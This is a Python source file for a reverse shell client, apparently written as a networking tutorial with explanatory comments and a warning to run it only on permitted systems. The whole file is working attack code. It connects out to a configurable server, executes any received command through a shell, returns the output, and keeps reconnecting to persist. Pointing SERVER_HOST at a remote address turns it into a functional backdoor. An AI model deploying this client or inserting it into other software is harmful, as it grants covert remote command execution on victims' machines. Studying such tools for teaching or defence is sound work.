"""
Reverse Shell CLIENT (Agent)
==============================
Run this on the TARGET machine AFTER the server is already listening.
It:
  1. Connects back to the server's IP + port  (that's the "reverse" part)
  2. Waits for commands
  3. Runs them in a subprocess and sends back stdout + stderr

Networking concepts used:
  - socket()   : creates a TCP endpoint
  - connect()  : actively connects to the server (opposite of accept())
  - send()     : sends command output back as bytes
  - recv()     : receives the command string

⚠️  ONLY run this on systems you own or have permission to test on.
"""

import socket
import subprocess
import time
import sys

# ── Change this to the SERVER's IP address ──────────────────────────────────
SERVER_HOST = "127.0.0.1"   # localhost for testing on the same machine
SERVER_PORT = 9999
BUFFER      = 4096
RECONNECT_DELAY = 5          # seconds to wait before retrying a connection
# ────────────────────────────────────────────────────────────────────────────


def connect_and_serve():
    """
    Core loop:
      1. Connect to the server.
      2. Read a command.
      3. Execute it via subprocess.
      4. Send back the output.
      5. Repeat until the server closes the connection.
    """

    print(f"[*] Connecting to {SERVER_HOST}:{SERVER_PORT} …")

    # AF_INET + SOCK_STREAM = IPv4 TCP (same as the server)
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

    try:
        # connect() completes the TCP three-way handshake with the server
        sock.connect((SERVER_HOST, SERVER_PORT))
        print(f"[+] Connected to server at {SERVER_HOST}:{SERVER_PORT}")
    except Exception as e:
        print(f"[-] Could not connect: {e}")
        return False   # signal caller to retry

    try:
        while True:
            # ── receive a command from the server ──
            raw = sock.recv(BUFFER)
            if not raw:
                # Empty bytes = server closed the connection cleanly
                print("[-] Server disconnected.")
                break

            cmd = raw.decode(errors="replace").strip()
            if not cmd:
                continue

            print(f"[>] Executing: {cmd}")

            # ── execute the command ──
            # subprocess.run() spawns a real shell process.
            # shell=True lets us run multi-word commands like "ls -la /tmp".
            # capture_output=True captures both stdout and stderr.
            # timeout=15 prevents hanging on commands like "sleep 999".
            try:
                result = subprocess.run(
                    cmd,
                    shell=True,
                    capture_output=True,
                    timeout=15,
                )
                # Combine stdout and stderr so the user sees everything
                output = result.stdout + result.stderr

                if not output:
                    output = b"(no output)\n"

            except subprocess.TimeoutExpired:
                output = b"[!] Command timed out after 15 s\n"
            except Exception as e:
                output = f"[!] Execution error: {e}\n".encode()

            # ── send the output back ──
            # TCP is a stream — there's no built-in "end of message" marker.
            # We send a sentinel so the server knows output is complete.
            output += b"\n[cmd_done]\n"
            sock.sendall(output)   # sendall() keeps sending until all bytes are sent

    except Exception as e:
        print(f"[-] Runtime error: {e}")
    finally:
        sock.close()
        print("[-] Socket closed.")

    return True   # connection was made (even if later dropped)


def main():
    """Keep trying to connect (useful if the server restarts)."""
    while True:
        connected = connect_and_serve()
        if not connected:
            print(f"[*] Retrying in {RECONNECT_DELAY}s …")
        else:
            print(f"[*] Session ended. Retrying in {RECONNECT_DELAY}s …")
        time.sleep(RECONNECT_DELAY)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[*] Client stopped by user.")
        sys.exit(0)
